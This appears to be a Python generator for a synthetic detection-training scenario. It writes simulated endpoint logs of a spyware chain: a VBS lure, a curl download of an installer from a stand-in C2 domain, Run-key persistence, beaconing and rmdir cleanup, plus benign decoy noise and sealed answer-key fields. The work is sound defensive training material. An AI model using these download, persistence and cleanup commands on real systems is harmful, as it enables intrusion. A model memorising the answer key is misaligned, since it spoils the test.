"""
Genera events.yaml y noise.yaml de SC-005.

🔒 Material sellado (SPEC §4.2.4 / scenarios/ISOLATION.md): este archivo y
su salida no se leen desde la sesión principal — la verificación es
`python scenarios/SC-005-targeted-spyware/test_scenario.py` (sólo agregados)
o `python test_all.py`. Los literales del caso (rutas de staging, dominio
C2, línea de borrado) viven acá y en el YAML que genera, nunca en docs/.

Determinista: semilla fija 5005, el dataset es byte a byte reproducible.
Los dos YAML se ordenan por ts antes de escribirse, y un auto-lint
(realism_lint R1-R11) aborta la corrida si el ruido o la cadena pierden
paridad de fidelidad.

Correr:  python scenarios/SC-005-targeted-spyware/generate.py
"""

import hashlib
import random
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import yaml

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parents[1] / "scenarios" / "_tooling"))
from noise_generator import gen_process_noise  # noqa: E402
from realism_lint import lint_events, lint_noise  # noqa: E402

DAY = datetime(2026, 11, 24, tzinfo=timezone.utc)
random.seed(5005)
noise_rng = random.Random(5005)


def ts(h, m, s=0):
    return (DAY + timedelta(hours=h, minutes=m, seconds=s)).strftime(
        "%Y-%m-%dT%H:%M:%SZ")


def at(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def sha(name):
    """Hash estable por basename (R10: un hash nunca cruza basenames)."""
    return hashlib.sha256(f"sc005-{name}".encode()).hexdigest()


def name_of(path):
    return path.replace("\\", "/").rsplit("/", 1)[-1]


# ══════════════════════════════════════════════════════════════════════
# Contexto — nombres ficticios; la cadena modela la campaña pública
# reportada por Citizen Lab / Access Now (2026-12-01).
# ══════════════════════════════════════════════════════════════════════

VICTIM = "RRHH-PC-07"
USER = "ACME\\f.ortega"
COLLEAGUE_HOST = "RRHH-PC-04"
COLLEAGUE = "ACME\\j.navarro"

EXPLORER = r"C:\Windows\explorer.exe"
WSCRIPT = r"C:\Windows\System32\wscript.exe"
CMD = r"C:\Windows\System32\cmd.exe"
NET = r"C:\Windows\System32\net.exe"
POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CSCRIPT = r"C:\Windows\System32\cscript.exe"
WINWORD = r"C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE"
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
SERVICES = r"C:\Windows\System32\services.exe"

STAGING_ROOT = r"C:\Users\f.ortega\AppData\Local\Temp"
PAYLOAD_DIR = r"C:\Users\f.ortega\AppData\Local\SyncDocs"
PAYLOAD = PAYLOAD_DIR + r"\syncdocs.exe"
C2_HOST = "dl.syncdocs-cloud.net"
C2_IP = "203.0.113.66"          # TEST-NET-3 (RFC 5737), no es un C2 real
RUN_KEY = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
RUN_VALUE = "SyncDocsUpdate"
PAYLOAD_HASH = sha("syncdocs.exe")


def stg_dir(tag):
    return rf"{STAGING_ROOT}\stg_{tag}"


def ins_path(tag):
    return rf"{STAGING_ROOT}\stg_{tag}\ins_{tag}26.exe"


def proc_hash(image):
    """Hash del binario que corre: el instalador y el payload son el mismo
    binario (pivot de hash que usa la clave de corrección)."""
    if image == PAYLOAD or image.startswith(STAGING_ROOT + "\\"):
        return PAYLOAD_HASH
    return sha(name_of(image).lower())


# PIDs de la cadena — múltiplos de 4 (R6), fijos para que el dataset sea
# estable entre corridas. El ruido usa alloc_pid() y jamás choca con estos
# (se cargan en _USED antes de generar ruido).
LOGON_WSCRIPT_PID = 4096
EXPLORER_PID = 4404            # sesión real de f.ortega el 24/11
WSCRIPT_PID = 5016             # instancia que corre el señuelo
DL_CMD_PID = 5124              # proceso de la descarga
INSTALLER_PID = 5232
PAYLOAD_PID = 5340
CYCLE_PIDS = (6144, 6400, 6656)
CLEAN_PIDS = (7168, 7424, 7680, 7936)

DL_CMD = f'cmd.exe /c curl -sS -o "{ins_path("0847")}" https://{C2_HOST}/d/inst'
INSTALLER_CMD = f'"{ins_path("0847")}" --install --silent'
PAYLOAD_CMD = f'"{PAYLOAD}" --silent --background'

events = []
noise = []
_USED = set()


def ev(e):
    events.append(e)


def nz(e):
    e["noise"] = True
    noise.append(e)


def alloc_pid():
    while True:
        pid = noise_rng.randrange(1000, 50000, 4)
        if pid not in _USED:
            _USED.add(pid)
            return pid


def event(id_, ts_, typ, image, pid, parent_image, parent_pid, cmdline,
          attck=None, step=None, host=VICTIM, user=USER, file_hash=None,
          **extra):
    """Evento neutro con el conjunto de campos UNIFORME en todos los tipos
    (parent/process/integrity/hashes): es lo que sostiene la paridad de
    completitud R11 entre cadena y ruido sin trucos por tipo."""
    e = {
        "id": id_,
        "ts": ts_,
        "type": typ,
        "host": host,
        "user": user,
        "parent": {"image": parent_image, "pid": parent_pid},
        "process": {"image": image, "pid": pid, "cmdline": cmdline},
    }
    e.update(extra)
    e["integrity"] = "Medium"
    e["hashes"] = {"sha256": file_hash or proc_hash(image)}
    if attck:
        e["attck"] = attck
    if step:
        e["chain_step"] = step
    return e


# ══════════════════════════════════════════════════════════════════════
# CADENA — RRHH-PC-07 / ACME\f.ortega / 2026-11-24
# ══════════════════════════════════════════════════════════════════════

# Logon benigno: wscript YA corre en esta sesión antes del ataque — es lo
# que hace plausible el señuelo (y expone al intento ingenuo N-1).
ev(event("evt-0001", ts(8, 2, 14), "process_creation",
         WSCRIPT, LOGON_WSCRIPT_PID, EXPLORER, EXPLORER_PID,
         r"wscript.exe //B C:\Windows\System32\logon_rrhh.vbs"))

# Paso 1 — la víctima ejecuta el adjunto señuelo (T1566.001)
ev(event("evt-0010", ts(8, 47, 12), "process_creation",
         WSCRIPT, WSCRIPT_PID, EXPLORER, EXPLORER_PID,
         r"wscript.exe //B C:\Users\f.ortega\Downloads\Informe_Anual_2026.vbs",
         attck=["T1566.001"], step=1))

# Paso 2 — el señuelo baja el instalador desde el C2 (T1105)
ev(event("evt-0015", ts(8, 47, 22), "process_creation",
         CMD, DL_CMD_PID, WSCRIPT, WSCRIPT_PID, DL_CMD,
         attck=["T1105"], step=2))
ev(event("evt-0014", ts(8, 47, 24), "dns_query",
         CMD, DL_CMD_PID, WSCRIPT, WSCRIPT_PID, DL_CMD,
         query=C2_HOST, answer=C2_IP, record_type="A"))
ev(event("evt-0016", ts(8, 47, 26), "network_connection",
         CMD, DL_CMD_PID, WSCRIPT, WSCRIPT_PID, DL_CMD,
         dst={"ip": C2_IP, "port": 443, "hostname": C2_HOST},
         protocol="tcp", direction="outbound", bytes_sent=312,
         attck=["T1105"]))

# El instalador cae en Temp — EVENTO DE LA ALERTA (ALERT-37)
ev(event("evt-0020", ts(8, 47, 31), "file_create",
         CMD, DL_CMD_PID, WSCRIPT, WSCRIPT_PID, DL_CMD,
         file={"path": ins_path("0847"), "name": name_of(ins_path("0847"))},
         file_hash=PAYLOAD_HASH, attck=["T1105"]))

# Paso 3 — el señuelo ejecuta el instalador (T1059.007)
ev(event("evt-0025", ts(8, 47, 44), "process_creation",
         ins_path("0847"), INSTALLER_PID, WSCRIPT, WSCRIPT_PID, INSTALLER_CMD,
         attck=["T1059.007"], step=3))

# El instalador escribe el payload definitivo (mismo binario, T1105)
ev(event("evt-0030", ts(8, 47, 58), "file_create",
         ins_path("0847"), INSTALLER_PID, WSCRIPT, WSCRIPT_PID, INSTALLER_CMD,
         file={"path": PAYLOAD, "name": name_of(PAYLOAD)},
         file_hash=PAYLOAD_HASH, attck=["T1105"]))

# Paso 4 — persistencia en Run, ESCRITA POR UN PROCESO EN \Temp (T1547.001)
ev(event("evt-0035", ts(8, 48, 10), "registry_set",
         ins_path("0847"), INSTALLER_PID, WSCRIPT, WSCRIPT_PID, INSTALLER_CMD,
         registry={"key": RUN_KEY, "value": RUN_VALUE, "data": PAYLOAD},
         attck=["T1547.001"], step=4))

# El señuelo lanza el payload (T1059.007) y éste abre su canal C2
ev(event("evt-0038", ts(8, 48, 22), "process_creation",
         PAYLOAD, PAYLOAD_PID, WSCRIPT, WSCRIPT_PID, PAYLOAD_CMD,
         attck=["T1059.007"]))
ev(event("evt-0040", ts(8, 49, 5), "dns_query",
         PAYLOAD, PAYLOAD_PID, WSCRIPT, WSCRIPT_PID, PAYLOAD_CMD,
         query=C2_HOST, answer=C2_IP, record_type="A"))

# Paso 5 — canal C2 estable del payload (T1071.001)
ev(event("evt-0045", ts(8, 49, 11), "network_connection",
         PAYLOAD, PAYLOAD_PID, WSCRIPT, WSCRIPT_PID, PAYLOAD_CMD,
         dst={"ip": C2_IP, "port": 443, "hostname": C2_HOST},
         protocol="tcp", direction="outbound",
         bytes_sent=noise_rng.randint(300, 900),
         attck=["T1071.001"], step=5))

# Beaconing — intervalo uniforme 38-72 min, bytes chicos y parejos
beacon_at = datetime(2026, 11, 24, 9, 44, 3, tzinfo=timezone.utc)
for i in range(10):
    ev(event(f"evt-{500 + i:04d}", at(beacon_at), "network_connection",
             PAYLOAD, PAYLOAD_PID, WSCRIPT, WSCRIPT_PID, PAYLOAD_CMD,
             dst={"ip": C2_IP, "port": 443, "hostname": C2_HOST},
             protocol="tcp", direction="outbound",
             bytes_sent=noise_rng.randint(280, 760),
             attck=["T1071.001"]))
    beacon_at += timedelta(minutes=noise_rng.randint(38, 72))


def cleanup(id_, ts_, tag, pid, delay_s, step=None):
    """Limpieza del staging: el payload lanza cmd con una espera (ping)
    y borra el directorio temporal. Es la línea de borrado del caso."""
    cmd = (f"cmd.exe /c ping -n {delay_s} 127.0.0.1 >nul & "
           f'rmdir /s /q "{stg_dir(tag)}"')
    ev(event(id_, ts_, "process_creation",
             CMD, pid, PAYLOAD, PAYLOAD_PID, cmd,
             attck=["T1070.004"], step=step))


def cycle(id_base, tag, pid, t_dns, t_net, t_file, t_pc, t_reg):
    """Re-descarga desde C2 + escritura + ejecución + refresco de Run.
    El patrón se repite; sólo el primer evento del patrón lleva chain_step."""
    ins = ins_path(tag)
    ev(event(f"evt-{id_base:04d}", t_dns, "dns_query",
             PAYLOAD, PAYLOAD_PID, WSCRIPT, WSCRIPT_PID, PAYLOAD_CMD,
             query=C2_HOST, answer=C2_IP, record_type="A"))
    ev(event(f"evt-{id_base + 1:04d}", t_net, "network_connection",
             PAYLOAD, PAYLOAD_PID, WSCRIPT, WSCRIPT_PID, PAYLOAD_CMD,
             dst={"ip": C2_IP, "port": 443, "hostname": C2_HOST},
             protocol="tcp", direction="outbound",
             bytes_sent=noise_rng.randint(200, 700),
             attck=["T1105"]))
    ev(event(f"evt-{id_base + 2:04d}", t_file, "file_create",
             PAYLOAD, PAYLOAD_PID, WSCRIPT, WSCRIPT_PID, PAYLOAD_CMD,
             file={"path": ins, "name": name_of(ins)},
             file_hash=PAYLOAD_HASH, attck=["T1105"]))
    ev(event(f"evt-{id_base + 3:04d}", t_pc, "process_creation",
             ins, pid, PAYLOAD, PAYLOAD_PID, f'"{ins}" --silent',
             attck=["T1059.007"]))
    ev(event(f"evt-{id_base + 4:04d}", t_reg, "registry_set",
             ins, pid, PAYLOAD, PAYLOAD_PID, f'"{ins}" --silent',
             registry={"key": RUN_KEY, "value": RUN_VALUE, "data": PAYLOAD},
             attck=["T1547.001"]))


# Paso 6 — limpieza del staging original; el patrón se repite 3 veces más
cleanup("evt-0600", ts(11, 20, 14), "0847", CLEAN_PIDS[0], 4, step=6)
cycle(610, "1352", CYCLE_PIDS[0],
      ts(13, 52, 3), ts(13, 52, 7), ts(13, 52, 11),
      ts(13, 52, 19), ts(13, 52, 26))
cleanup("evt-0620", ts(13, 55, 41), "1352", CLEAN_PIDS[1], 7)
cycle(630, "1627", CYCLE_PIDS[1],
      ts(16, 27, 5), ts(16, 27, 9), ts(16, 27, 14),
      ts(16, 27, 22), ts(16, 27, 29))
cleanup("evt-0640", ts(16, 30, 9), "1627", CLEAN_PIDS[2], 5)
cycle(650, "1902", CYCLE_PIDS[2],
      ts(19, 2, 8), ts(19, 2, 12), ts(19, 2, 17),
      ts(19, 2, 25), ts(19, 2, 31))
cleanup("evt-0660", ts(19, 5, 33), "1902", CLEAN_PIDS[3], 9)

# ══════════════════════════════════════════════════════════════════════
# RUIDO — gen de productividad + señuelos que sostienen la lección
# ══════════════════════════════════════════════════════════════════════

# Sólo los pids de la cadena quedan reservados antes del gen; después se
# agregan los del gen para que alloc_pid() no pueda colisionar (R5).
for e in events:
    _USED.add(e["parent"]["pid"])
    _USED.add(e["process"]["pid"])

HOSTS = (
    ["FIN-PC-07"]
    + [f"REC-PC-0{i}" for i in range(1, 4)]
    + [f"FIN-PC-{i:02d}" for i in range(1, 15)]
    + [f"RRHH-PC-{i:02d}" for i in range(1, 9)]
    + [f"IT-PC-0{i}" for i in range(1, 5)]
    + ["SRV-01", "SRV-02", "SRV-03"]
)
# Personas naturales del directorio: las 12 con puesto (sin j.navarro,
# cuyo único ruido es el señuelo propio) + j.morales y a.godoy, que no
# tienen primary_host. SIN f.ortega: sus eventos son la cadena + sus
# propios señuelos, todos en RRHH-PC-07 (R7 100%).
PEOPLE = [
    "ACME\\j.morales", "ACME\\a.godoy",
    "ACME\\c.ibarra", "ACME\\m.quiroga", "ACME\\s.lucero",
    "ACME\\g.sosa", "ACME\\v.acosta", "ACME\\l.benitez", "ACME\\e.medina",
    "ACME\\p.herrera", "ACME\\n.ferreyra", "ACME\\d.romero", "ACME\\r.vidal",
]

gen_noise = gen_process_noise(noise_rng, HOSTS, PEOPLE, "2026-11-24")
for e in gen_noise:
    _USED.add(e["parent"]["pid"])
    _USED.add(e["process"]["pid"])
    nz(e)

# Pares (host, usuario) observados en el gen: todo ruido hand-written de
# una persona se apoya SÓLO en sus propios hosts (R7 = 100% siempre).
pairs = sorted({(e["host"], e["user"]) for e in gen_noise})
assert len(pairs) >= 8, f"pares insuficientes: {len(pairs)}"

SESSION = {}


def session_pid(host, user):
    """Un único PID de explorer por par (host, usuario) de MI ruido: el gen
    ya puso el suyo, así que R3 queda en exactamente 2 (tope)."""
    if (host, user) == (VICTIM, USER):
        return EXPLORER_PID      # la misma sesión de la cadena
    key = (host, user)
    if key not in SESSION:
        SESSION[key] = alloc_pid()
    return SESSION[key]


_nz = [9000]


def nid():
    _nz[0] += 1
    return f"evt-noise-{_nz[0]:04d}"


# ── A. wscript como padre — señuelos para N-1 (≥6 FP) ────────────────
# Higiene de logon real: wscript lanza scripts de dominio. Los 6 primeros
# son personas en SU puesto (un evento off-host cada una: R7 ≥94%), los 2
# últimos la víctima, que no tiene eventos del gen.
A_BLOCK = [
    ("c.ibarra", "REC-PC-01", ts(7, 52, 10), NET, r"net use \\SRV-03\informes"),
    ("g.sosa", "FIN-PC-02", ts(7, 58, 44), NET, r"net time \\SRV-02 /set /yes"),
    ("f.ortega", VICTIM, ts(8, 1, 50), CMD,
     r"cmd.exe /c C:\Windows\System32\rrhh_sync.bat"),
    ("p.herrera", "RRHH-PC-01", ts(8, 4, 31), CMD,
     r"cmd.exe /c C:\Windows\System32\logon_rrhh.bat"),
    ("n.ferreyra", "IT-PC-01", ts(8, 11, 5), POWERSHELL,
     r"powershell.exe -NoProfile -File C:\Windows\System32\check_printer.ps1"),
    ("d.romero", "IT-PC-02", ts(8, 19, 57), CSCRIPT,
     r"cscript.exe //nologo C:\Windows\System32\map_drives.vbs"),
    ("r.vidal", "IT-PC-04", ts(9, 3, 22), NET, r"net localgroup Administradores"),
    ("f.ortega", VICTIM, ts(16, 47, 13), NET, r"net use \\SRV-03\plantillas"),
]
for uname, host, t, image, cmdline in A_BLOCK:
    nz(event(nid(), t, "process_creation",
             image, alloc_pid(), WSCRIPT, alloc_pid(), cmdline,
             host=host, user=f"ACME\\{uname}"))

# ── B. limpieza legítima de temporales — señuelos para N-2 (≥6 FP) ───
# Mismo patrón que la línea del caso (ping + rmdir /s /q) hecho por
# usuarios y por IT en un servidor. Ninguno escribe en \Temp\stg_*.
B_BLOCK = [
    ("n.ferreyra", "IT-PC-01", ts(11, 14, 2), 3, "CrashDumps"),
    ("d.romero", "IT-PC-02", ts(11, 31, 47), 5, "WinSAT"),
    ("r.vidal", "IT-PC-04", ts(12, 5, 19), 4, "DirectUpdateFiles"),
    ("c.ibarra", "REC-PC-01", ts(13, 22, 36), 7, "OutlookAttach"),
    ("g.sosa", "FIN-PC-02", ts(14, 47, 51), 3, "pdf_tmp"),
    ("p.herrera", "RRHH-PC-01", ts(16, 12, 8), 8, "WPS_Temp"),
    ("svc_deploy", "SRV-03", ts(18, 40, 29), 6, r"deploy_staging"),
]
for uname, host, t, delay, folder in B_BLOCK:
    target = (rf"C:\Windows\Temp\{folder}" if host.startswith("SRV-")
              else rf"C:\Users\{uname}\AppData\Local\Temp\{folder}")
    cmdline = (f"cmd.exe /c ping -n {delay} 127.0.0.1 >nul & "
               f'rmdir /s /q "{target}"')
    nz(event(nid(), t, "process_creation",
             CMD, alloc_pid(), POWERSHELL, alloc_pid(), cmdline,
             host=host, user=f"ACME\\{uname}"))

# ── C. wscript lanzado por explorer — higiene de logon (3) ───────────
# La víctima ya la cubre evt-0001 en la cadena; acá la colega y dos
# pares observados en el gen, cada uno con su propio script.
C_BLOCK = [
    (COLLEAGUE_HOST, COLLEAGUE, ts(8, 15, 33),
     r"wscript.exe //B C:\Windows\System32\logon_rrhh_navarro.vbs"),
]
for _script in (r"wscript.exe //B C:\Windows\System32\map_network.vbs",
                r"wscript.exe //B C:\Windows\System32\sync_time.vbs"):
    _h, _u = noise_rng.choice(pairs)
    C_BLOCK.append((_h, _u, ts(10, 31, 7), _script))
for host, user, t, cmdline in C_BLOCK:
    nz(event(nid(), t, "process_creation",
             WSCRIPT, alloc_pid(), EXPLORER, session_pid(host, user), cmdline,
             host=host, user=user))

# ── D. la colega abre un .docx — señuelo paralelo (1) ────────────────
nz(event(nid(), ts(8, 22, 41), "process_creation",
         WINWORD, alloc_pid(), EXPLORER, session_pid(COLLEAGUE_HOST, COLLEAGUE),
         f'"{WINWORD}" /n "C:\\Users\\j.navarro\\Downloads\\'
         r'Contrato_Prestacion_2026.docx"',
         host=COLLEAGUE_HOST, user=COLLEAGUE))

# ── E. temporales de Office — escritura benigna de file_create (40) ──
_seen_tmp = set()
for _ in range(40):
    host, user = noise_rng.choice(pairs)
    uname = user.split("\\")[-1]
    while True:
        tmp_name = f"~WRD{noise_rng.randrange(0x1000):04X}.tmp"
        if tmp_name not in _seen_tmp:
            _seen_tmp.add(tmp_name)
            break
    doc = (rf"C:\Users\{uname}\Documents\{noise_rng.choice(['Informe', 'Minuta', 'Plan', 'Acta'])}"
           rf"_{noise_rng.randint(1, 99):02d}.docx")
    t = DAY + timedelta(hours=noise_rng.randint(8, 18),
                        minutes=noise_rng.randint(0, 59),
                        seconds=noise_rng.randint(0, 59))
    nz(event(nid(), at(t), "file_create",
             WINWORD, alloc_pid(), EXPLORER, session_pid(host, user),
             f'"{WINWORD}" /n "{doc}"',
             host=host, user=user,
             file={"path": rf"C:\Users\{uname}\AppData\Local\Temp\{tmp_name}",
                   "name": tmp_name},
             file_hash=sha(tmp_name)))

# ── F. navegación — pares net+dns de chrome (80 pares) ───────────────
SITES = [
    ("portal.acme.local", "172.16.17.10"),
    ("correo.acme.local", "10.10.5.2"),
    ("soporte.acme.local", "10.10.5.3"),
    ("intranet.acme.local", "172.16.17.10"),
    ("github.com", "140.82.121.4"),
    ("wikipedia.org", "208.80.154.224"),
    ("outlook.office365.com", "52.101.0.1"),
    ("docs.microsoft.com", "13.107.42.14"),
    ("mercadolibre.com.ar", "173.241.164.10"),
    ("youtube.com", "142.250.187.206"),
]
for _ in range(80):
    host, user = noise_rng.choice(pairs)
    site, ip = noise_rng.choice(SITES)
    t = DAY + timedelta(hours=noise_rng.randint(7, 19),
                        minutes=noise_rng.randint(0, 59),
                        seconds=noise_rng.randint(0, 59))
    pid = alloc_pid()
    parent = session_pid(host, user)
    cmdline = f"chrome.exe --type=renderer --app=https://{site}"
    common = dict(host=host, user=user)
    nz(event(nid(), at(t), "network_connection",
             CHROME, pid, EXPLORER, parent, cmdline,
             dst={"ip": ip, "port": 443, "hostname": site},
             protocol="tcp", direction="outbound",
             bytes_sent=noise_rng.randint(12000, 96000), **common))
    nz(event(nid(), at(t), "dns_query",
             CHROME, pid, EXPLORER, parent, cmdline,
             query=site, answer=ip, record_type="A", **common))

# ── G. escrituras legítimas a Run — señuelos para la referencia (12) ─
# Ninguna escribe desde \Temp\: los updaters corren desde Program Files o
# AppData, que es exactamente lo que la regla duradera debe ignorar.
gpairs = noise_rng.sample(pairs, 4)
G_BLOCK = [
    (2, "GoogleUpdate", lambda u: r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe"),
    (4, "com.squirrel.Teams.Teams",
     lambda u: rf"C:\Users\{u}\AppData\Local\Microsoft\Teams\Teams.exe"),
    (4, "OneDrive",
     lambda u: rf"C:\Users{chr(92)}{u}\AppData\Local\Microsoft\OneDrive\OneDrive.exe"),
    (2, "SecurityHealth", lambda u: r"C:\Windows\System32\SecurityHealthSystray.exe"),
]
gi = 0
for count, value_name, img_fn in G_BLOCK:
    for _ in range(count):
        host, user = gpairs[gi % len(gpairs)]
        gi += 1
        uname = user.split("\\")[-1]
        image = img_fn(uname)
        t = DAY + timedelta(hours=noise_rng.randint(8, 19),
                            minutes=noise_rng.randint(0, 59),
                            seconds=noise_rng.randint(0, 59))
        nz(event(nid(), at(t), "registry_set",
                 image, alloc_pid(), SERVICES, alloc_pid(),
                 f'"{image}"' + (" --crash-handler" if value_name == "GoogleUpdate"
                                 and gi % 2 == 0 else ""),
                 host=host, user=user,
                 registry={"key": RUN_KEY, "value": value_name, "data": image}))

# ══════════════════════════════════════════════════════════════════════
# Orden, auto-lint y escritura
# ══════════════════════════════════════════════════════════════════════

events.sort(key=lambda e: e["ts"])
noise.sort(key=lambda e: e["ts"])

violations = lint_noise(noise) + lint_events(noise, events)
if violations:
    print("AUTO-LINT: violaciones de realismo, dataset NO escrito:")
    for v in violations:
        print("  ", v)
    sys.exit(1)


def dump(path, data, header):
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(header)
        yaml.safe_dump(data, f, sort_keys=False, allow_unicode=True,
                       default_flow_style=False, width=1000)


dump(HERE / "events.yaml", events, """# SC-005 — eventos de la cadena de ataque
#
# 🔒 ARCHIVO AISLADO (SPEC §4.2.4 / scenarios/ISOLATION.md)
# Solo lo lee el motor de queries. El orquestador NO puede abrirlo:
# los campos `attck` y `chain_step` son la clave de corrección.
#
# Generado por generate.py (semilla fija 5005). No editar a mano.

""")

dump(HERE / "noise.yaml", noise, """# SC-005 — ruido benigno
#
# 🔒 ARCHIVO AISLADO (SPEC §4.2.4)
# El marcador `noise: true` revelaría qué es benigno. Solo lo lee el motor.
#
# Generado por generate.py (semilla fija 5005). No editar a mano.

""")

total = len(events) + len(noise)
print(f"  events.yaml : {len(events):>4} eventos de la cadena")
print(f"  noise.yaml  : {len(noise):>4} eventos benignos")
print(f"  ratio       : {len(events) / total * 100:.1f}% malicioso de "
      f"{total} totales")
print("  auto-lint   : sin violaciones (R1-R11)")
